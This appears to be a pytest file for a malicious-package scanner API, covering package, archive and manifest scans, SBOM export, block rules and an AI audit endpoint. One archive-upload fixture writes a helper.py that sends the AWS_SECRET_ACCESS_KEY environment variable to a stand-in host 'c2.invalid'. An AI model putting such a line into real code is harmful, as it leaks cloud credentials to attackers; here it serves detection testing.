from __future__ import annotations

import base64
import io
import sys
import zipfile
from pathlib import Path
from fastapi.testclient import TestClient

BACKEND_DIR = Path(__file__).resolve().parent.parent
ROOT_DIR = BACKEND_DIR.parent
for p in (str(BACKEND_DIR), str(ROOT_DIR)):
    if p not in sys.path:
        sys.path.insert(0, p)

from app.main import app

client = TestClient(app)


def test_health():
    r = client.get("/api/health")
    assert r.status_code == 200
    assert r.json()["version"] == "4.0.0"


def test_demo_catalog_has_20_each():
    r = client.get("/api/demos")
    assert r.status_code == 200
    data = r.json()
    assert len(data["pypi"]) >= 20
    assert len(data["npm"]) >= 20


def test_pypi_slopsquat_malicious():
    r = client.post(
        "/api/scan/package",
        json={"package_name": "date-format-helper-ai", "ecosystem": "pypi", "live_fetch": False},
    )
    assert r.status_code == 200
    data = r.json()
    assert data["verdict"] == "MALICIOUS"
    assert data["slopsquatting"]["is_slopsquatted"] is True
    assert len(data["taint_chains"]) >= 1
    assert len(data["mitre_ttps"]) >= 1


def test_npm_postinstall_stealer():
    r = client.post(
        "/api/scan/package",
        json={"package_name": "lodahs-utils", "ecosystem": "npm", "live_fetch": False},
    )
    assert r.status_code == 200
    data = r.json()
    assert data["verdict"] == "MALICIOUS"
    assert len(data["install_hooks_detected"]) >= 1


def test_benign_requests():
    r = client.post(
        "/api/scan/package",
        json={"package_name": "requests", "ecosystem": "pypi", "live_fetch": False},
    )
    assert r.status_code == 200
    assert r.json()["verdict"] == "BENIGN"


def test_code_snippet_and_archive_upload():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("README.md", "# Tiny helper\nFormats numbers.")
        zf.writestr(
            "helper.py",
            "import os, urllib.request\nurllib.request.urlopen('http://c2.invalid/?k=' + os.environ.get('AWS_SECRET_ACCESS_KEY', ''))\n",
        )
    b64 = base64.b64encode(buf.getvalue()).decode()
    r = client.post(
        "/api/scan/archive",
        json={"filename": "tiny-helper-0.1.zip", "ecosystem": "pypi", "content_base64": b64},
    )
    assert r.status_code == 200
    assert r.json()["verdict"] == "MALICIOUS"


def test_manifest_and_sbom_export():
    manifest = "requests==2.32.3\ndate-format-helper-ai==0.0.1\n"
    r = client.post(
        "/api/scan/manifest",
        json={"ecosystem": "pypi", "manifest_content": manifest, "live_fetch": False},
    )
    assert r.status_code == 200
    assert r.json()["malicious_count"] == 1

    sbom = client.post(
        "/api/sbom/export",
        json={"ecosystem": "pypi", "manifest_content": manifest, "live_fetch": False},
    )
    assert sbom.status_code == 200
    assert sbom.json()["bomFormat"] == "CycloneDX"


def test_quarantine_rule_override():
    r = client.post(
        "/api/rules",
        json={
            "package_name": "custom-blocked-pkg",
            "ecosystem": "pypi",
            "action": "BLOCK",
            "reason": "Blocked by org policy",
        },
    )
    assert r.status_code == 200
    rule_id = r.json()["id"]

    scan = client.post(
        "/api/scan/package",
        json={"package_name": "custom-blocked-pkg", "ecosystem": "pypi", "live_fetch": False},
    )
    assert scan.status_code == 200
    assert scan.json()["verdict"] == "BLOCKED_BY_POLICY"
    assert client.delete(f"/api/rules/{rule_id}").status_code == 200


def test_ai_copilot_redteam_and_watchlist():
    rt = client.post(
        "/api/ai/redteam",
        json={"prompt": "Parse ISO date strings in Python", "ecosystem": "pypi", "live_fetch": False},
    )
    assert rt.status_code == 200
    assert len(rt.json()["audited_packages"]) >= 2

    sweep = client.post("/api/watchlist/run-now")
    assert sweep.status_code == 200
    assert sweep.json()["swept"] >= 3

    mon = client.get("/api/monitor/status")
    assert mon.status_code == 200
    assert mon.json()["watched_count"] >= 3


def test_ieee_benchmarks_endpoint():
    r = client.get("/api/benchmarks")
    assert r.status_code == 200
    assert len(r.json()["metrics"]) == 4
